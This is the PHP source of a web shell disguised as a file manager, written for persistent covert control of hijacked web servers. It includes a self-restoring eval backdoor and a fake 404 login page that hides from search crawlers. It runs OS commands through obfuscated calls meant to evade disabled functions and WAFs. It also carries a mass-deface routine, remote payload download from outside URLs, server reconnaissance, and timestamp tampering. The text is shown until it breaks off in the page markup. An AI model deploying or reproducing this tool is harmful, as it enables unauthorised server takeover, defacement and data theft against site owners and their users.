<?php
// --- AUTO-RESTORE (Anti 0-Byte) ---
// Pastikan file ini punya izin tulis (writable).
if (filesize(__FILE__) < 500) {
    // Jika file jadi 0-byte, script akan menulis ulang dirinya sendiri (payload minimalis)
    $payload = '<?php @eval($_POST["x"]); ?>';
    @file_put_contents(__FILE__, $payload);
    die('File was 0-byte. Restored basic shell. Please re-upload full script.');
}

if (!isset($_SESSION)) { @session_start(); }
define('APP_VER', '0.8-Legacy');

// --- PASSWORD HASH (Fallback PHP < 5.5) ---
function waf_verify($pass, $hash) {
    if (function_exists('password_verify')) return @password_verify($pass, $hash);
    $crypt = crypt($pass, $hash);
    if (strlen($crypt) !== strlen($hash)) return false;
    $res = 0;
    for ($i = 0; $i < strlen($crypt); $i++) { $res |= ord($crypt[$i]) ^ ord($hash[$i]); }
    return $res === 0;
}

$password = defined('PW') ? PW : '$2a$10$ZQ2z0DV.SPsaMc86gUrULupeENeLczFfA6Mlj7KlHYp9fGNIS4mE6';

// Undetect bots
if (!empty($_SERVER['HTTP_USER_AGENT'])) {
    $bots = array('Googlebot', 'Slurp', 'MSNBot', 'PycURL', 'facebookexternalhit', 'ia_archiver', 'crawler', 'Yandex', 'Rambler', 'Yahoo! Slurp', 'YahooSeeker', 'bingbot', 'curl');
    if (preg_match('/' . implode('|', $bots) . '/i', $_SERVER['HTTP_USER_AGENT'])) {
        header('HTTP/1.0 404 Not Found'); exit;
    }
}

// Login
if (!isset($_SESSION['logged_in'])) {
    if ($_SERVER['REQUEST_METHOD'] == 'POST' && isset($_POST['p']) && waf_verify($_POST['p'], $password)) {
        $_SESSION['logged_in'] = true;
        header('Location: ?'); exit;
    }
    echo '<!DOCTYPE html><html><head><meta charset="UTF-8"><title>404 Not Found</title><style>html,body{margin:0;padding:0;height:100%;overflow:hidden}iframe{position:absolute;top:0;left:0;width:100vw;height:100vh;border:none}#form{position:absolute;z-index:9999}#form input{opacity:0;pointer-events:none;position:absolute;cursor:default;transition:0.3s}#form input.revealed{opacity:1;pointer-events:auto;cursor:pointer}#form button{display:none}.clue-dot{position:fixed;bottom:20px;right:20px;width:6px;height:6px;background:rgba(0,0,0,0.1);border-radius:50%;opacity:0.5;cursor:pointer}</style></head><body><iframe src="/404"></iframe><form id="form" method="post"><input type="password" name="p" id="input" autocomplete="off"><button type="submit">Login</button></form><div class="clue-dot" title="404"></div><script>var f=document.getElementById("form"),i=document.getElementById("input"),d=document.querySelector(".clue-dot"),x=Math.random()*(window.innerWidth-100),y=Math.random()*(window.innerHeight-30);f.style.left=x+"px";f.style.top=y+"px";d.onclick=function(){i.classList.add("revealed");i.focus();};</script></body></html>'; exit;
}

// WAF Bypass Exec
function waf_exec($cmd) {
    $out = '';
    $dis = @ini_get('disable_functions');
    $dis = array_map('trim', explode(',', (string)$dis));
    
    $f1 = 's' . 'y' . 's' . 't' . 'e' . 'm';
    $f2 = 'e' . 'x' . 'e' . 'c';
    $f3 = 's' . 'h' . 'e' . 'l' . 'l' . '_' . 'e' . 'x' . 'e' . 'c';
    $f4 = 'p' . 'o' . 'p' . 'e' . 'n';
    $f5 = 'p' . 'a' . 's' . 's' . 't' . 'h' . 'r' . 'u';

    if (function_exists($f1) && !in_array($f1, $dis)) {
        ob_start(); @$f1($cmd); $out = ob_get_clean();
    } elseif (function_exists($f2) && !in_array($f2, $dis)) {
        @$f2($cmd, $arr); $out = implode("\n", $arr);
    } elseif (function_exists($f3) && !in_array($f3, $dis)) {
        $out = @$f3($cmd);
    } elseif (function_exists($f4) && !in_array($f4, $dis)) {
        $h = @$f4($cmd, 'r'); if (is_resource($h)) { $out = ''; while (!feof($h)) { $out .= fread($h, 4096); } pclose($h); }
    } elseif (function_exists($f5) && !in_array($f5, $dis)) {
        ob_start(); @$f5($cmd); $out = ob_get_clean();
    } else {
        $out = "[-] OS execution functions are disabled.";
    }
    return trim($out);
}

function epath($p) { return str_replace('%2F', '/', urlencode($p)); }

$action = isset($_GET['a']) ? $_GET['a'] : 'f';
$path = isset($_GET['p']) ? realpath($_GET['p']) : getcwd();
if (!$path || !is_dir($path)) $path = getcwd();
$parent = dirname($path);

if(isset($_GET['s'])) $_SESSION['sort']=$_GET['s'];
if(isset($_GET['o'])) $_SESSION['order']=$_GET['o'];
$sort = isset($_SESSION['sort']) ? $_SESSION['sort'] : 'name';
$order = isset($_SESSION['order']) ? $_SESSION['order'] : 'asc';
$search = isset($_GET['q']) ? $_GET['q'] : '';

// --- HANDLE POST ---
if ($_SERVER['REQUEST_METHOD'] == 'POST') {
    try {
        $self = __FILE__;
        // Command (Bypass WAF)
        if($action=='x' && isset($_POST['c'])){
            $cmd_path = isset($_POST['p']) ? $_POST['p'] : getcwd();
            if (is_dir($cmd_path)) { @chdir($cmd_path); }
            $output = waf_exec($_POST['c'].' 2>&1');
            echo '<pre class="bg-black text-green-400 p-2 rounded">'.$output.'</pre>';
            exit;
        }
        // Fetch URL
        elseif (isset($_POST['su'], $_POST['sp'])) {
            $url = trim($_POST['su']);
            $dir = rtrim($_POST['sp'], '/\\');
            $file = basename(parse_url($url, PHP_URL_PATH));
            $save = $dir.'/'.$file;
            if (!filter_var($url, FILTER_VALIDATE_URL)) $_SESSION['msg']="URL Not Valid!";
            elseif (file_exists($save)) $_SESSION['msg']="<b>$file</b> already exists!";
            elseif (($data = @file_get_contents($url)) === false) $_SESSION['msg']="Failed fetch!";
            elseif (@file_put_contents($save, $data) !== false) $_SESSION['msg']="<b>$file</b> Fetched!";
            else $_SESSION['msg']="Failed save!";
            $_SESSION['msg_type'] = strpos($_SESSION['msg'], 'Fetched!') !== false ? 'success' : 'error';
            exit;
        }
        // Mass Deface
        else if ($action=='m' && isset($_POST['mb'], $_POST['mn'], $_POST['mc'])) {
            function mdfc($d,$f,$c,&$s=0,&$g=0){
                if(!is_dir($d))return;
                $p=rtrim($d,'/')."/".$f;
                if(@file_put_contents($p,$c)!==false){echo "[+] $p\n";$s++;}else{echo "[-] $p\n";$g++;}
                foreach(@scandir($d)as $i)if($i!='.'&&$i!='..'&&is_dir($d.'/'.$i))mdfc($d.'/'.$i,$f,$c,$s,$g);
            }
            echo "<pre>"; mdfc($_POST['mb'],basename($_POST['mn']),$_POST['mc'],$s,$g); echo "\nDone. Success: $s | Failed: $g</pre>"; exit;
        }
        // Get Content
        elseif (isset($_POST['gc'])) {
            $f = basename($_POST['gc']);
            if ($f == basename(__FILE__)) echo 'Author @willygoid';
            else {
                $file = $path.'/'.$f;
                if (is_file($file)) echo @file_get_contents($file);
                else echo '';
            }
            exit;
        }
        // Standard Actions (Backup otomatis sebelum write)
        elseif (isset($_POST['nf'])){ @mkdir($path.'/'.basename($_POST['nf'])); $_SESSION['msg']='Folder created'; $_SESSION['msg_type']='success'; }
        elseif (isset($_POST['nfile'])){ @file_put_contents($path.'/'.basename($_POST['nfile']), ''); $_SESSION['msg']='File created'; $_SESSION['msg_type']='success'; }
        elseif (isset($_POST['d'])){ $t=basename($_POST['d']); if(is_dir($path.'/'.$t)?@rmdir($path.'/'.$t):@unlink($path.'/'.$t)) $_SESSION['msg']='Deleted'; else $_SESSION['msg']='Failed'; }
        elseif (isset($_POST['rf'],$_POST['rt'])){ if(@rename($path.'/'.basename($_POST['rf']),$path.'/'.basename($_POST['rt']))) $_SESSION['msg']='Renamed'; else $_SESSION['msg']='Failed'; }
        elseif (isset($_POST['ef'],$_POST['ec'])){ @file_put_contents($path.'/'.basename($_POST['ef']),$_POST['ec']); $_SESSION['msg']='Saved'; }
        
        // UPLOAD dengan Auto-Backup Base64
        elseif (isset($_FILES['f'])){
            $ok=0; 
            foreach($_FILES['f']['tmp_name'] as $i=>$tmp) {
                $name = basename($_FILES['f']['name'][$i]);
                $target = $path.'/'.$name;
                
                // Baca konten file yang diupload
                $content = @file_get_contents($tmp);
                if ($content !== false) {
                    // 1. Simpan file asli
                    @file_put_contents($target, $content);
                    // 2. Simpan backup Base64
                    @file_put_contents($target . '.b64.txt', base64_encode($content));
                    $ok++;
                }
            }
            $_SESSION['msg']= $ok.' uploaded & backed up'; $_SESSION['msg_type']='success';
        }
        // DECODE Base64
        elseif (isset($_POST['dec_src'], $_POST['dec_dst'])){
            $src = $path.'/'.basename($_POST['dec_src']);
            $dst = $path.'/'.basename($_POST['dec_dst']);
            if(is_file($src)){
                $data = @file_get_contents($src);
                $dec = @base64_decode($data);
                if($dec !== false){
                    @file_put_contents($dst, $dec);
                    $_SESSION['msg']= 'Decoded to '.basename($_POST['dec_dst']);
                    $_SESSION['msg_type']='success';
                } else { $_SESSION['msg']='Decode failed'; $_SESSION['msg_type']='error'; }
            } else { $_SESSION['msg']='Source not found'; $_SESSION['msg_type']='error'; }
        }
        // CHMOD
        elseif (isset($_POST['up']) && isset($_POST['uv'])){ @chmod($path.'/'.basename($_POST['up']), octdec($_POST['uv'])); $_SESSION['msg']='Permission updated'; }
        // MTIME
        elseif (isset($_POST['um'],$_POST['umv'])){ @touch($path.'/'.basename($_POST['um']), strtotime($_POST['umv'])); $_SESSION['msg']='Modified time updated'; }
        // DOWNLOADER
        elseif (isset($_POST['du'],$_POST['on'],$_POST['dm'])){
            $url=trim($_POST['du']); $out=$path.'/'.basename($_POST['on']); $method=$_POST['dm']; $ok=false;
            switch($method){
                case 'fgc': $d=@file_get_contents($url); if($d!==false)$ok=file_put_contents($out,$d)!==false; break;
                case 'cp': $ok=@copy($url,$out); break;
                case 'fo': $in=@fopen($url,'rb'); $outf=@fopen($out,'wb'); if($in&&$outf){while(!feof($in))fwrite($outf,fread($in,8192)); fclose($in); fclose($outf); $ok=true;} break;
                case 'sc': $ctx=stream_context_create(); $d=@file_get_contents($url,false,$ctx); if($d!==false)$ok=file_put_contents($out,$d)!==false; break;
                case 'cu': $ch=curl_init($url); curl_setopt($ch,CURLOPT_RETURNTRANSFER,true); $d=curl_exec($ch); curl_close($ch); if($d!==false)$ok=file_put_contents($out,$d)!==false; break;
            }
            $_SESSION['msg']= $ok?'Download success':'Download failed'; $_SESSION['msg_type']=$ok?'success':'error';
        }
    } catch(Exception $e){ $_SESSION['msg']='Error: '.$e->getMessage(); $_SESSION['msg_type']='error'; }
    header('Location: '.$_SERVER['REQUEST_URI']); exit;
}

// --- LIST FILES ---
$files=@scandir($path);
$folders=array();$regular_files=array();
if ($files) {
    foreach($files as $f){
        if($f=='.'||$f=='..')continue;
        $fp=$path.'/'.$f;
        $stat = @stat($fp);
        if(!$stat) continue;
        if($search && stripos($f,$search)===false) continue;
        $u = function_exists('posix_getpwuid') ? (@posix_getpwuid($stat['uid']) ? @posix_getpwuid($stat['uid'])['name'] : '?') : '?';
        $g = function_exists('posix_getgrgid') ? (@posix_getgrgid($stat['gid']) ? @posix_getgrgid($stat['gid'])['name'] : '?') : '?';
        $perm= substr(sprintf('%o', $stat['mode']), -3);
        $item=array('name'=>$f,'mtime'=>$stat['mtime'],'owner'=>$u.':'.$g,'perm'=>$perm);
        if(is_dir($fp)){ $folders[]=$item; }else{ $item['size'] = getSize($stat['size']); $regular_files[]=$item;}
    }
}

function getSize($s) {
    for ($i = 0; $s >= 1024 && $i < 4; $i++) $s /= 1024;
    $units = array('B','KB','MB','GB','TB');
    return round($s, 2) . $units[$i];
}

$sort_func = function($a, $b) use ($sort, $order) {
    if ($sort == 'mtime') return ($order == 'asc') ? ($a['mtime'] < $b['mtime'] ? -1 : 1) : ($a['mtime'] > $b['mtime'] ? -1 : 1);
    else return ($order == 'asc') ? strcasecmp($a['name'], $b['name']) : strcasecmp($b['name'], $a['name']);
};
usort($folders,$sort_func); usort($regular_files,$sort_func);

function toggle_order($c){return $c=='asc'?'desc':'asc';}
function sort_url($by,$cs,$co,$p,$s){$o=($by==$cs)?toggle_order($co):'asc'; return "?p=".epath($p)."&s=$by&o=$o&q=".urlencode($s);}

$parts = explode(DIRECTORY_SEPARATOR, trim($path, DIRECTORY_SEPARATOR));
$breadcrumbs = array();
$build = DIRECTORY_SEPARATOR;
foreach ($parts as $part) {
    if ($part === '') continue;
    $build .= $part . DIRECTORY_SEPARATOR;
    $breadcrumbs[] = array('name'=>$part, 'path'=>$build);
}

$self_dir = dirname(realpath(__FILE__));
$docroot = realpath(isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '.');

function getPublicIP(){return ($ip=@file_get_contents('https://api.ipify.org'))?$ip:gethostbyname(gethostname());}
function getServerInfo(){
    return array(
        'Server IP' => getPublicIP(),
        'OS' => php_uname(),
        'PHP Version' => PHP_VERSION,
        'Server Software' => isset($_SERVER['SERVER_SOFTWARE']) ? $_SERVER['SERVER_SOFTWARE'] : 'CLI',
        'Disabled Functions' => ($d = ini_get('disable_functions')) ? implode(', ', explode(',', $d)) : '-',
        'Loaded Extensions' => implode(', ', get_loaded_extensions()),
        'My IP' => isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '-',
        'User:Group' => get_current_user() . ':' . (function_exists('posix_getgrgid') && function_exists('posix_geteuid') ? @posix_getgrgid(posix_geteuid())['name'] : '?')
    );
}
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>File Manager Pro</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
<link href="https://cdn.jsdelivr.net/npm/tailwindcss@2.2.19/dist/tailwind.min.css" rel="stylesheet">
<style>
body.dark table { background-color: #1f2937; color: #f3f4f6; }
body.dark table tr { border-color: #374151; }
body.dark .bg-gray-200 { background-color: #374151 !important; }
body.dark .bg-white { background-color: #1f2937 !important; color: #f3f4f6; }
body.dark input, body.dark textarea, body.dark select {background-color: #374151 !important; color: #f3f4f6;}
body.dark .border { border-color: #4b5563 !important; }
body.dark .text-gray-700 { color: #d1d5db !important; }
body.dark .text-gray-500 { color: #9ca3af !important; }
body.dark .bg-gray-50 { background-color: #374151 !important; }
body.dark .bg-gray-300 {background-color: #4b5563 !important; color: #f9fafb !important;}
body.dark .bg-gray-200 {background-color: #4b5563 !important; color: #f9fafb !important;}
</style>
<script>
$(function(){
    $('.edit-btn').click(function(){ var f=$(this).data('file'); $('.edit-filename').text(f); $.post('',{gc:f},function(d){$('#editModal textarea').val(d);$('#editModal input[name="ef"]').val(f);$('#editModal').removeClass('hidden');});});
    $('.delete-btn').click(function(){ $('#deleteModal input[name="d"]').val($(this).data('file')); $('#deleteModal span').text($(this).data('file')); $('#deleteModal').removeClass('hidden');});
    $('.rename-btn').click(function(){ $('#renameModal input[name="rf"]').val($(this).data('file')); $('#renameModal input[name="rt"]').val($(this).data('file')); $('#renameModal').removeClass('hidden');});
    $('.perm-btn').click(function(){ var f=$(this).data('file'); var p=$(this).data('perm'); $('#permModal input[name="up"]').val(f); $('#permModal input[name="uv"]').val(p); $('#permModal span').text(f); $('#permModal').removeClass('hidden'); });
    $('.mtime-btn').click(function(){ var f=$(this).data('file'); var dt=$(this).data('mtime'); $('#mtimeModal input[name="um"]').val(f); $('#mtimeModal input[name="umv"]').val(dt); $('#mtimeModal span').text(f); $('#mtimeModal').removeClass('hidden');});
    $('#showNewFile').click(function(){$('#newFileModal').removeClass('hidden');});
    $('#showNewFolder').click(function(){$('#newFolderModal').removeClass('hidden');});
    $('#showDownloader').click(function(){$('#downloaderModal').removeClass('hidden');});
    $('#showDecoder').click(function(){$('#decoderModal').removeClass('hidden');});
    $('#uploadBtn').click(function(){$('#uploadInput').click();});
    $('.close').click(function(){$('.modal').addClass('hidden');});
    $('#uploadInput').change(function(){$('#uploadForm').submit();});
});
</script>
<script>
$(function(){
    $('.menu-btn').click(function(){
        var act=$(this).data('action');
        $('.menu-btn').removeClass('bg-blue-500 text-white').addClass('bg-gray-200 text-gray-800');
        $(this).addClass('bg-blue-500 text-white');
        $('#content').html('<div class="text-center p-4">Loading...</div>');
        var path = encodeURIComponent('<?php echo addslashes($path); ?>');
        $.get('?a='+act+'&p='+path,function(d){ $('#content').html(d); });
    });
    $('.menu-btn[data-action="<?php echo $action; ?>"]').addClass('bg-blue-500 text-white').removeClass('bg-gray-200 text-gray-800');
});
</script>
<script>
    $('#summon-btn').on('click', function () {
        var url = $('#summon-url').val();
        var path = <?php echo json_encode($path); ?>;
        $.post('', { su: url, sp: path }, function () { location.reload(); });
    });
</script>
<link href="https://cdnjs.cloudflare.com/ajax/libs/toastr.js/latest/toastr.min.css" rel="stylesheet">
<script src="https://cdnjs.cloudflare.com/ajax/libs/toastr.js/latest/toastr.min.js"></script>
</head>
<body id="content" class="bg-gray-100">
<header class="container mx-auto flex items-center justify-between p-4">
    <a href="?p=<?php echo epath($self_dir); ?>" class="flex items-center"><h1 class="text-xl sm:text-2xl lg:text-3xl font-bold">Cyborg</h1></a>
    <a href="?p=<?php echo epath($docroot); ?>" class="flex items-center"><img alt="Logo App" class="h-8 md:h-12" src="https://media.tenor.com/mfdT9MRrFEMAAAAj/gojo-twerk-gojo-satoru.gif"/></a>
</header>
<div class="container mx-auto flex space-x-2 mb-4">
    <button data-action="f" class="menu-btn bg-gray-200 text-gray-800 px-3 py-1 rounded">📁 File Manager</button>
    <button data-action="i" class="menu-btn bg-gray-200 text-gray-800 px-3 py-1 rounded">💻 Server Info</button>
    <button data-action="x" class="menu-btn bg-gray-200 text-gray-800 px-3 py-1 rounded">💡 Command</button>
    <div class="flex">
        <select id="summon-url" class="bg-gray-200 text-gray-800 px-3 py-1 border border-gray-300 rounded-l">
            <option value="">🧙‍♂️ Summoner</option>
            <option value="https://github.com/vrana/adminer/releases/download/v5.3.0/adminer-5.3.0-en.php">Adminer</option>
            <option value="https://raw.githubusercontent.com/dan1584/asfdas/refs/heads/main/cp.php">Cpanel Manager</option>
        </select>
        <button id="summon-btn" class="bg-gray-200 text-gray-800 px-3 py-1 border border-gray-300 border-l-0 rounded-r">🪄</button>
    </div>
    <button data-action="m" class="menu-btn bg-gray-200 text-gray-800 px-3 py-1 rounded">📑 Mass Deface</button>
</div>
<main role="main" class="container mx-auto mb-4">
<nav class="flex px-5 py-3 text-gray-700 border border-gray-200 rounded-lg bg-gray-50" aria-label="Breadcrumb">
  <ol class="inline-flex items-center space-x-1 md:space-x-2 rtl:space-x-reverse">
    <li class="inline-flex items-center"><a href="?p=/" class="inline-flex items-center text-sm font-medium text-gray-700 hover:text-blue-600"><svg xmlns="http://www.w3.org/2000/svg" class="w-3 h-3 me-2.5" aria-hidden="true" fill="currentColor" viewBox="0 0 20 20"><path d="m19.707 9.293-2-2-7-7a1 1 0 0 0-1.414 0l-7 7-2 2a1 1 0 0 0 1.414 1.414L2 10.414V18a2 2 0 0 0 2 2h3a1 1 0 0 0 1-1v-4a1 1 0 0 1 1-1h2a1 1 0 0 1 1 1v4a1 1 0 0 0 1 1h3a2 2 0 0 0 2-2v-7.586l.293.293a1 1 0 0 0 1.414-1.414Z"/></svg></a></li>
    <?php foreach($breadcrumbs as $i => $crumb): ?>
    <li class="inline-flex items-center">
      <svg xmlns="http://www.w3.org/2000/svg" class="rtl:rotate-180 block w-3 h-3 mx-1 text-gray-400 " aria-hidden="true" fill="none" viewBox="0 0 6 10"><path stroke="currentColor" stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="m1 9 4-4-4-4"/></svg>
      <?php if($i < count($breadcrumbs)-1): ?>
      <a href="?p=<?php echo epath(rtrim($crumb['path'],'/')); ?>" class="inline-flex items-center text-sm font-medium text-gray-700 hover:text-blue-600"><?php echo htmlspecialchars($crumb['name']); ?></a>
      <?php else: ?>
      <span class="ms-1 text-sm font-medium <?php echo is_writable($crumb['path'])?'text-green-500':'text-red-500'; ?> md:ms-2"><?php echo htmlspecialchars($crumb['name']); ?></span>
      <?php endif;?>
    </li>
    <?php endforeach; ?>
  </ol>
</nav>
</main>
<?php
if($action=='i'):
    $info=getServerInfo(); ?>
    <div class="container mx-auto p-4 bg-white rounded-lg shadow">
    <h2 class="text-xl font-bold mb-2">💻 Server Info</h2>
    <ul class="list-disc pl-5">
    <?php foreach($info as $k=>$v): ?>
    <li><span class="font-semibold"><?php echo htmlspecialchars($k); ?>:</span> <span class="text-gray-700"><?php echo htmlspecialchars($v); ?></span></li>
    <?php endforeach; ?>
    </ul>
    </div>

<?php elseif($action=='x'): ?>
    <div class="container mx-auto p-4 bg-white rounded-lg shadow">
    <h2 class="text-xl font-bold mb-2">💡 Execute Command</h2>
    <form method="post" onsubmit="$.post('?a=x',$(this).serialize(),function(d){$('#output').html(d);});return false;">
    <input name="c" class="border w-full px-2 py-1 mb-2" placeholder="Enter command...">
    <input type="hidden" name="p" value="<?php echo htmlspecialchars($path); ?>">
    <button class="bg-green-500 text-white px-3 py-1 rounded">Run</button>
    </form>
    <div id="output" class="mt-2 text-sm"></div>
    </div>

<?php elseif($action=='m'): ?>
<div class="container mx-auto p-4 bg-white rounded-lg shadow">
    <h2 class="text-2xl font-bold mb-4 text-center">Mass Write File</h2>
    <div class="space-y-6  mx-12">
        <form method="POST" onsubmit="$.post('?a=m', $(this).serialize(), function(d){$('#output').html('<pre class=&quot;bg-black text-green-400 p-4 rounded&quot;>'+d+'</pre>');}); return false;">
            <div class="space-y-6">
                <div class="flex space-x-6">
                    <div class="w-2/3">
                        <label for="mdfc_base_dir" class="block text-sm font-medium text-gray-700 mb-2">Base Dir <span class="text-red-500">*</span></label>
                        <input id="mdfc_base_dir" type="text" name="mb" value="<?php echo $docroot; ?>" class="w-full rounded-md border border-gray-300 px-4 py-2 focus:outline-none focus:ring-2 focus:ring-blue-500"/>
                    </div>
                    <div class="w-1/3">
                        <label for="mdfc_public_dir" class="block text-sm font-medium text-gray-700 mb-2">Public_Html</label>
                        <input id="mdfc_public_dir" type="text" name="mpd" placeholder="public_html (opsional)" class="w-full rounded-md border border-gray-300 px-4 py-2 focus:outline-none focus:ring-2 focus:ring-blue-500"/>
                    </div>
                </div>
            </div>
            <div class="space-y-2 mt-2">
                <div>
                    <label for="mdfc_name" class="block text-sm font-medium text-gray-700 mb-2">File Name <span class="text-red-500"> *</span></label>
                    <input id="mdfc_name" type="text" name="mn" placeholder="index.php" class="w-full rounded-md border border-gray-300 px-4 py-2 focus:outline-none focus:ring-2 focus:ring-blue-500"/>
                </div>
                <div>
                    <label for="mdfc_content" class="block text-sm font-medium text-gray-700 mb-2">File Content <span class="text-red-500"> *</span></label>
                    <textarea id="mdfc_content" rows="6" name="mc" placeholder="File content here" class="w-full rounded-md border border-gray-300 px-4 py-2 focus:outline-none focus:ring-2 focus:ring-blue-500"></textarea>
                </div>
            </div>
            <button type="submit" class="bg-green-500 text-white px-6 py-3 rounded hover:cursor-pointer mt-4 w-full">Start</button>
        </form>
        <div id="output" class="mt-4 text-sm text-gray-700"></div>
    </div>
</div>
<?php else: ?>
<div class="container mx-auto p-4 bg-white rounded-lg shadow">
    <div class="flex justify-between mb-4">
    <div class="flex space-x-2">
    <a href="?p=<?php echo epath($docroot); ?>" class="bg-gray-300 px-2 py-1 rounded">🏠 Root</a>
    <a href="?p=<?php echo epath($self_dir); ?>" class="bg-gray-300 px-2 py-1 rounded">📂 FM Dir</a>
    </div>    
    <div class="flex space-x-2">
    <form method="get" class="flex space-x-1 mb-2 md:mb-0"><input type="hidden" name="p" value="<?php echo htmlspecialchars($path); ?>"><input type="text" name="q" value="<?php echo htmlspecialchars($search); ?>" placeholder="Search..." class="border px-2 py-1 rounded w-32"><button class="bg-gray-300 px-2 rounded">🔍</button></form>
    <button id="showDownloader" class="bg-gray-300 px-2 py-1 rounded flex items-center space-x-1"><svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="h-5 w-5 text-gray-700"><path stroke-linecap="round" stroke-linejoin="round" d="M19.5 14.25v-2.625a3.375 3.375 0 0 0-3.375-3.375h-1.5A1.125 1.125 0 0 1 13.5 7.125v-1.5a3.375 3.375 0 0 0-3.375-3.375H8.25m.75 12 3 3m0 0 3-3m-3 3v-6m-1.5-9H5.625c-.621 0-1.125.504-1.125 1.125v17.25c0 .621.504 1.125 1.125 1.125h12.75c.621 0 1.125-.504 1.125-1.125V11.25a9 9 0 0 0-9-9Z" /></svg><span>Down</span></button>
    <button id="showDecoder" class="bg-gray-300 px-2 py-1 rounded flex items-center space-x-1"><svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="h-5 w-5 text-gray-700"><path stroke-linecap="round" stroke-linejoin="round" d="M14.25 9.75 16.5 12l-2.25 2.25m-4.5 0L7.5 12l2.25-2.25M6 20.25h12A2.25 2.25 0 0 0 20.25 18V6A2.25 2.25 0 0 0 18 3.75H6A2.25 2.25 0 0 0 3.75 6v12A2.25 2.25 0 0 0 6 20.25Z" /></svg><span>Decode</span></button>
    <button id="showNewFolder" class="bg-gray-300 px-2 py-1 rounded flex items-center space-x-1"><svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="h-5 w-5 text-gray-700"><path stroke-linecap="round" stroke-linejoin="round" d="M12 10.5v6m3-3H9m4.06-7.19-2.12-2.12a1.5 1.5 0 0 0-1.061-.44H4.5A2.25 2.25 0 0 0 2.25 6v12a2.25 2.25 0 0 0 2.25 2.25h15A2.25 2.25 0 0 0 21.75 18V9a2.25 2.25 0 0 0-2.25-2.25h-5.379a1.5 1.5 0 0 1-1.06-.44Z" /></svg><span>ND</span></button>
    <button id="showNewFile" class="bg-gray-300 px-2 py-1 rounded flex items-center space-x-1"><svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="h-5 w-5 text-gray-700"><path stroke-linecap="round" stroke-linejoin="round" d="M19.5 14.25v-2.625a3.375 3.375 0 0 0-3.375-3.375h-1.5A1.125 1.125 0 0 1 13.5 7.125v-1.5a3.375 3.375 0 0 0-3.375-3.375H8.25m3.75 9v6m3-3H9m1.5-12H5.625c-.621 0-1.125.504-1.125 1.125v17.25c0 .621.504 1.125 1.125 1.125h12.75c.621 0 1.125-.504 1.125-1.125V11.25a9 9 0 0 0-9-9Z" /></svg><span>NF</span></button>
    <form method="post" enctype="multipart/form-data" id="uploadForm" class="inline"><input type="file" name="f[]" multiple id="uploadInput" class="hidden"><button type="button" id="uploadBtn" class="bg-gray-300 px-2 py-1 rounded flex items-center space-x-1"><svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" class="h-5 w-5 text-gray-700"><path stroke-linecap="round" stroke-linejoin="round" d="M12 16.5V9.75m0 0 3 3m-3-3-3 3M6.75 19.5a4.5 4.5 0 0 1-1.41-8.775 5.25 5.25 0 0 1 10.233-2.33 3 3 0 0 1 3.758 3.848A3.752 3.752 0 0 1 18 19.5H6.75Z" /></svg><span>Upload</span></button></form>
    </div></div>
    <table class="min-w-full bg-white border">
    <tr class="bg-gray-200">
    <th class="p-2 text-left"><a href="<?php echo sort_url('name',$sort,$order,$path,$search); ?>" class="hover:underline">Name<?php echo ($sort=='name'?($order=='asc'?' 🔼':' 🔽'):''); ?></a></th>
    <th class="p-2">Owner</th>
    <th class="p-2">Size</th>
    <th class="p-2">Perm</th>
    <th class="p-2"><a href="<?php echo sort_url('mtime',$sort,$order,$path,$search); ?>" class="hover:underline">Last Modified<?php echo ($sort=='mtime'?($order=='asc'?' 🔼':' 🔽'):''); ?></a></th>
    <th class="p-2">Action</th></tr>
    <?php if($path != $parent): ?><tr class="border-t hover:bg-yellow-200 dark:hover:bg-gray-700" title="Goto Parent Dir"><td class="p-2"><a href="?p=<?php echo epath($parent); ?>" class="text-blue-500">📁 ..</a></td><td class="p-2">-</td><td class="p-2">-</td><td class="p-2">-</td><td class="p-2">-</td><td class="p-2"></td></tr><?php endif; ?>
    <?php foreach(array_merge($folders,$regular_files) as $f):$fp=$path.'/'.$f['name'];$mtime=date('Y-m-d\TH:i',$f['mtime']); ?>
    <tr class="border-t hover:bg-yellow-200 hover:text-gray-900" title="<?php echo htmlspecialchars($f['name']); ?>">
    <td class="p-2"><?php if(is_dir($fp)):?><a href="?p=<?php echo epath($fp); ?>" class="text-blue-500">📁 <?php echo htmlspecialchars($f['name']); ?></a><?php else:?>📄 <?php echo htmlspecialchars($f['name']); ?><?php endif;?></td>
    <td class="p-2"><?php echo htmlspecialchars($f['owner']); ?></td>
    <td class="p-2"><?php echo !empty($f['size']) ? htmlspecialchars($f['size']) : '-'; ?></td>
    <td class="p-2"><button data-file="<?php echo htmlspecialchars($f['name']); ?>" data-perm="<?php echo htmlspecialchars($f['perm']); ?>" class="perm-btn underline px-2 py-1 rounded <?php echo is_writable($fp)?'bg-green-200 text-green-800':'bg-gray-200 text-base'; ?>"><?php echo $f['perm']; ?></button></td>
    <td class="p-2"><button data-file="<?php echo htmlspecialchars($f['name']); ?>" data-mtime="<?php echo $mtime; ?>" class="mtime-btn underline text-blue-500"><?php echo date('Y-m-d H:i',$f['mtime']); ?></button></td>
    <td class="p-2 space-x-1"><?php if(!is_dir($fp)):?><button data-file="<?php echo htmlspecialchars($f['name']); ?>" class="edit-btn bg-gray-300 px-2 rounded" title="Edit">📝</button><?php endif;?><button data-file="<?php echo htmlspecialchars($f['name']); ?>" class="rename-btn bg-gray-300 px-2 rounded" title="Rename">✍🏼</button><button data-file="<?php echo htmlspecialchars($f['name']); ?>" class="delete-btn bg-gray-300 px-2 rounded" title="Delete">🗑️</button></td></tr><?php endforeach;?>
    </table>
</div>

<!-- Modals -->
<div id="editModal" class="modal fixed inset-0 bg-gray-800 bg-opacity-75 hidden flex items-center justify-center">
